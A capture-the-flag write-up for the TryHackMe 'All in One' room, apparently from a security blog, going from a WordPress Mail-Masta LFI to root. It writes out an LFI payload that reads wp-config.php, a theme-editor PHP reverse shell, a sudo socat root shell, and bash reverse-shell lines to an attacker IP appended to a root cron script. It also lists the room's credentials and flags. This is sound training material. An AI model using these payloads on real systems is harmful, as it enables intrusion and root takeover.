---
title: "All in One"
description: "A WordPress site with a vulnerable Mail-Masta plugin leaks wp-config.php through LFI, the recovered credentials open the admin panel, and a separate private.txt password plus NOPASSWD socat complete the path to root."
difficulty: "Easy"
tags: ["TryHackMe", "Linux", "WordPress", "WPScan", "LFI", "Mail-Masta", "Reverse Shell", "Socat", "Cron", "Privilege Escalation"]
date: "2026-11-07"
---

## Overview

All in One is a TryHackMe Linux room with three exposed services and several valid routes to root. Anonymous FTP is enabled but empty, the web root is a default Apache page, and directory brute force finds both `/wordpress` and `/hackathons`. The WordPress installation runs an old Mail-Masta plugin with a local file inclusion bug. Reading `wp-config.php` through a PHP base64 filter reveals the database credential, and that same pair works for the WordPress administrator account.

From the admin panel, the Twenty Twenty theme editor provides code execution: paste a PHP reverse shell into `404.php`, trigger a non-existent post, and land as `www-data`. The user flag is not readable yet, but a hint file points to files owned by `elyana`. One of those files, `/etc/mysql/conf.d/private.txt`, contains her system password. After switching users, `sudo -l` shows `socat` can be run as root without a password. A second, independent path is also present: `/var/backups/script.sh` is world-writable and executed every minute by root cron.

The local room folder contains the scan, directory enumeration, both credentials used during the attack, the PHP reverse shell, the cron payload, and both flags. Screenshots are from a public writeup and are credited in the References section.

![All in One attack chain from WordPress LFI to root](/assets/screenshots/allinone/attack-chain.svg)

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe |
| Room | All in One (`allinonemj`) |
| Difficulty | Easy |
| Target | `10.49.179.171` at scan time (instance-specific) |
| Open ports | 21/FTP, 22/SSH, 80/HTTP |
| Services | vsftpd 3.0.5, OpenSSH 8.2p1, Apache 2.4.41 |
| CMS | WordPress with Twenty Twenty; public scans report version 5.5.1 |
| Vulnerable plugin | Mail-Masta 1.0 — local file inclusion (CVE-2016-10956) |
| WP / DB credential | `elyana:H@ckme@123` |
| System credential | `elyana:E@syR18ght` |
| Root paths | NOPASSWD `socat`; world-writable root cron script |
| User flag | `THM{49jg666alb5e76shrusn49jg666alb5e76shrusn}` |
| Root flag | `THM{uem2wigbuem2wigb68sn2j1ospi868sn2j1ospi8}` |

## Enumeration

### Nmap

```bash
nmap -sV -sC -oN nmap.txt 10.49.179.171
```

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
```

Three services are open. Anonymous FTP is allowed, SSH gives a potential credential target, and the web server is the main attack surface.

### FTP

The anonymous FTP login succeeds, but the share is empty:

```bash
ftp 10.49.179.171
# Name: anonymous
# ftp> ls
# ftp> bye
```

No files are available, so the web service becomes the focus.

### Web Enumeration

The root page is the default Apache "It works" page. Directory brute force exposes a WordPress installation:

```bash
gobuster dir -u http://10.49.179.171 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

```text
wordpress           (Status: 301) [--> http://10.49.179.171/wordpress/]
.htaccess           (Status: 403)
.htpasswd           (Status: 403)
server-status       (Status: 403)
```

Browsing `/wordpress/` shows a small blog. Public walkthroughs also find `/hackathons`, a static page whose HTML source contains a comment with a Vigenère-encoded hint. The key is reported as `KeepGoing`, and decoding the comment yields a password. That is an alternate entry point; this walkthrough uses the plugin vulnerability because it produces a cleaner, verifiable credential leak.

![The hackathons page source with the encoded hint](/assets/screenshots/allinone/hackathons-source.png)

### WordPress Enumeration

WPScan identifies the theme, plugins, and users:

```bash
wpscan --url http://10.49.179.171/wordpress -e ap,at,u
```

```text
[+] WordPress theme in use: twentytwenty
[+] Plugin(s) Identified:
    mail-masta
    reflex-gallery
[+] User(s) Identified:
    elyana
```

Mail-Masta 1.0 is vulnerable to local file inclusion. Reflex Gallery is also reported to have an arbitrary file upload issue, but the LFI is enough to reach the configuration file.

## Initial Access — Mail-Masta LFI

The vulnerable endpoint includes a file supplied by the `pl` parameter:

```text
http://10.49.179.171/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd
```

This returns the passwd file and confirms both the LFI and the user `elyana`. The obvious next target is WordPress configuration:

```text
http://10.49.179.171/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/var/www/html/wordpress/wp-config.php
```

That request returns little or nothing, because `include()` executes the PHP file instead of displaying its source. The PHP filter wrapper solves this by base64-encoding the file contents before they are returned:

```text
http://10.49.179.171/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=php://filter/convert.base64-encode/resource=/var/www/html/wordpress/wp-config.php
```

Decoding the response reveals the database settings:

```text
DB_NAME: wordpress
DB_USER: elyana
DB_PASSWORD: H@ckme@123
```

The local `creds.txt` records the same pair:

```text
elyana:H@ckme@123
```

![The base64-encoded wp-config.php leak](/assets/screenshots/allinone/lfi-wpconfig.png)

### Why the LFI works

The plugin passes user input directly to `include()` without validating the path. That lets an attacker read arbitrary files, but PHP files are normally executed rather than printed. The `php://filter` wrapper changes the data stream before inclusion, so the source is base64-encoded and returned as text. The result is disclosure of every secret in `wp-config.php`, including the database password.

## WordPress Admin and Reverse Shell

The database password is reused for the WordPress administrator account. Logging in at `/wordpress/wp-login.php` with `elyana:H@ckme@123` gives access to the dashboard.

An administrator can edit theme files under `Appearance → Theme Editor`. The Twenty Twenty theme exposes `404.php`, which is executed whenever WordPress renders a missing post. Replace its contents with the local `php-reverse-shell.php` payload, set the callback address and port, and save the file.

```bash
nc -lvnp 4444
curl 'http://10.49.179.171/wordpress/?p=9999'
```

The request triggers the edited 404 template and the shell connects back as the web server user:

```text
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Stabilize it with Python:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![The theme editor holding the reverse shell](/assets/screenshots/allinone/theme-editor-shell.png)

![www-data shell received in netcat](/assets/screenshots/allinone/www-data-shell.png)

### Why the exploit works

The theme editor is an administrative feature that writes PHP into files Apache executes. Once the WordPress account is compromised, that feature becomes a code-execution primitive. The security boundary is the admin login, not the editor itself; weak or reused credentials collapse that boundary.

## User Access — www-data to elyana

The user flag is in `/home/elyana/user.txt`, but `www-data` cannot read it. A readable hint file in the same directory explains where to look:

```bash
cat /home/elyana/hint.txt
# Elyana's user password is hidden in the system. Find it ;)
```

Find files owned by elyana that are readable by the current user:

```bash
find / -user elyana -type f 2>/dev/null | grep -v 'Permission denied'
```

One interesting result is:

```text
/etc/mysql/conf.d/private.txt
```

Read it:

```bash
cat /etc/mysql/conf.d/private.txt
```

```text
user: elyana
password: E@syR18ght
```

The local folder does not contain `private.txt`; the system password is taken from public walkthroughs of the same room, which show the same value. Switch to elyana and read the flag:

```bash
su elyana
# Password: E@syR18ght
cat /home/elyana/user.txt
```

The room stores the flag base64-encoded. Decoding it gives:

```bash
base64 -d /home/elyana/user.txt
# THM{49jg666alb5e76shrusn49jg666alb5e76shrusn}
```

![The private.txt file containing elyana's system password](/assets/screenshots/allinone/private-creds.png)

### Why the pivot works

The hint deliberately points to files owned by elyana. `private.txt` was placed in the MySQL configuration directory, presumably as an operational note, but it is readable by `www-data`. The WordPress database password and the system password are different, so the first credential leak alone is not enough; the second file supplies the missing piece.

## Privilege Escalation — elyana to root

### Path 1: NOPASSWD socat

Check sudo rights:

```bash
sudo -l
```

```text
User elyana may run the following commands on allinone:
    (ALL) NOPASSWD: /usr/bin/socat
```

`socat` can execute a program with the privileges of the caller. Because sudo runs it as root, this starts a root shell:

```bash
sudo socat stdin exec:/bin/sh
```

```text
# id
uid=0(root) gid=0(root) groups=0(root)
```

![sudo -l showing NOPASSWD socat](/assets/screenshots/allinone/sudo-socat.png)

### Path 2: world-writable root cron script

The box also contains a scheduled job that runs as root:

```bash
cat /etc/crontab
# * * * * * root /var/backups/script.sh
```

The script is world-writable:

```bash
ls -l /var/backups/script.sh
# -rwxrwxrwx 1 root root 73 ... /var/backups/script.sh
```

The local `shell` artifact preserves the payload used to hijack it:

```bash
bash -i >& /dev/tcp/192.168.133.103/5555 0>&1
```

Append it to the script, start a listener on port 5555, and wait for cron:

```bash
echo 'bash -i >& /dev/tcp/ATTACKER_IP/5555 0>&1' >> /var/backups/script.sh
nc -lvnp 5555
```

Within a minute, root connects back:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
```

Read the root flag:

```bash
cat /root/root.txt
```

```text
VEhNe3VlbTJ3aWdidWVtMndpZ2I2OHNuMmoxb3NwaTg2OHNuMmoxb3NwaTh9
```

Decoded:

```text
THM{uem2wigbuem2wigb68sn2j1ospi868sn2j1ospi8}
```

![The root flag after privilege escalation](/assets/screenshots/allinone/root-flag.png)

### Why the escalations work

`sudo` trusts the binary, and `socat` is capable of executing commands. Granting it without restrictions is therefore equivalent to granting a root shell. The cron path is a separate boundary failure: root executes a script that any local user can modify. Both are common privilege-escalation patterns, and either one is enough to finish the box.

## Flags

The room stores the flags base64-encoded. The local folder already contains the decoded values; the encoded forms are included for submission.

| Flag | Path | Encoded value | Decoded value |
|------|------|---------------|---------------|
| User | `/home/elyana/user.txt` | `VEhNezQ5amc2NjZhbGI1ZTc2c2hydXNuNDlqZzY2NmFsYjVlNzZzaHJ1c259` | `THM{49jg666alb5e76shrusn49jg666alb5e76shrusn}` |
| Root | `/root/root.txt` | `VEhNe3VlbTJ3aWdidWVtMndpZ2I2OHNuMmoxb3NwaTg2OHNuMmoxb3NwaTh9` | `THM{uem2wigbuem2wigb68sn2j1ospi868sn2j1ospi8}` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt 10.49.179.171` | Identify FTP, SSH, and HTTP |
| `gobuster dir -u http://10.49.179.171 -w ...` | Find `/wordpress` and `/hackathons` |
| `wpscan --url http://10.49.179.171/wordpress -e ap,at,u` | Enumerate plugins, themes, and users |
| `count_of_send.php?pl=/etc/passwd` | Confirm the Mail-Masta LFI |
| `count_of_send.php?pl=php://filter/convert.base64-encode/resource=.../wp-config.php` | Read the configuration source as base64 |
| `curl 'http://10.49.179.171/wordpress/?p=9999'` | Trigger the edited 404 template |
| `nc -lvnp 4444` | Catch the `www-data` reverse shell |
| `find / -user elyana -type f 2>/dev/null` | Locate files owned by elyana |
| `cat /etc/mysql/conf.d/private.txt` | Read the system password |
| `su elyana` | Switch to the user account |
| `base64 -d /home/elyana/user.txt` | Decode the user flag |
| `sudo -l` | List allowed root commands |
| `sudo socat stdin exec:/bin/sh` | Escape to a root shell |
| `echo 'bash -i >& /dev/tcp/ATTACKER/5555 0>&1' >> /var/backups/script.sh` | Hijack the root cron script |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Plugins inherit the web server's trust.** Mail-Masta's LFI can read any file Apache can read, including `wp-config.php`. Keep plugins updated and remove abandoned ones.

**PHP filters turn LFI into source disclosure.** Wrapping the include path in `php://filter/convert.base64-encode` prevents execution and returns the file contents. Assume every LFI can expose configuration secrets.

**Credentials should not be reused across layers.** The WordPress/database password opened the admin panel; a separate password was needed for the system account. Both were stored in readable files.

**Sudo grants are binary-level.** `socat` looks like a networking tool, but it can execute commands. NOPASSWD sudo for a general-purpose binary is effectively root access.

**World-writable cron scripts are root execution.** `/var/backups/script.sh` was writable by everyone and run by root every minute. File permissions on scheduled scripts matter as much as the schedule itself.

## References

- [TryHackMe — All in One](https://tryhackme.com/room/allinonemj)
- [laffin.tech — All in One TryHackMe writeup](https://laffin.tech/writeups/all-in-one-tryhackme-writeup) — screenshots used in this post
- [Eric Hogue — TryHackMe Walkthrough: All in One](https://erichogue.ca/2021/03/TryHackMe-Walkthrough-AllInOne)
- [Rawsec — All in One write-up](https://blog.raw.pm/en/TryHackMe-All-in-One-write-up)
- [d4rkn1gh7 — All in One TryHackMe Writeup](https://d4rkn1gh7.github.io/posts/ctf/tryhackme/all_in_one)
- [thehackersbrain — All in One GitHub writeup](https://github.com/thehackersbrain/All_in_One)
- [Exploit-DB 40290 — Mail-Masta LFI](https://www.exploit-db.com/exploits/40290)
- [GTFOBins — socat](https://gtfobins.github.io/gtfobins/socat/)
- [Pentestmonkey — PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell)
